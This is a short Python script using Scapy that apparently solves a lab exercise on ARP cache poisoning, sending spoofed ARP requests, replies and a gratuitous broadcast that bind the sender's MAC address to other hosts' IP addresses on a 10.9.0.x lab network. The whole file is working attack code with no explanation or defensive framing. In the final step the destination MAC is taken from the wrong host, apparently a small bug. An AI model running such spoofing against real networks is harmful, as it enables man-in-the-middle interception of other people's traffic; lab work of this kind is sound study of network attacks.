#!/usr/bin/python3

from scapy.all import *

# TASK 1A - ARP Request (Fake B Mac to A)

TARGET_IP = "10.9.0.5"
FAKE_IP = "10.9.0.6"
MY_IP = get_if_addr(conf.iface)
MY_MAC = get_if_hwaddr(conf.iface)

arp = ARP()
arp.psrc = FAKE_IP
arp.hwsrc = MY_MAC
arp.pdst = TARGET_IP
arp.hwdst = getmacbyip(TARGET_IP)
arp.op = 1
send(arp, verbose=False)
print("TASK-1A Complete!!")

# TASK 1B: Arp Reply (Fake B Mac to A)

arp.op = 2
send(arp, verbose=False)
print("TASK-1B Complete!!")

# TASK 1C: ARP Gratuitous Request (Fake B Mac to everybody)
eth = Ether()
eth.dst = "ff:ff:ff:ff:ff:ff"
eth.src = MY_MAC

arp = ARP()
arp.psrc = FAKE_IP
arp.pdst = FAKE_IP
arp.hwsrc = MY_MAC
arp.hwdst = "ff:ff:ff:ff:ff:ff"
arp.op = 1

frame = eth / arp

sendp(frame)
print("TASK-1C Complete!!")

# TASK 2
# STEP1: ARP Request (FAKE A MAC to B)

arp = ARP()
arp.psrc = TARGET_IP
arp.hwsrc = MY_MAC
arp.pdst = FAKE_IP
arp.hwdst = getmacbyip(TARGET_IP)
arp.op = 1
send(arp, verbose=False)
print("TASK-2 STEP1 Complete!!")
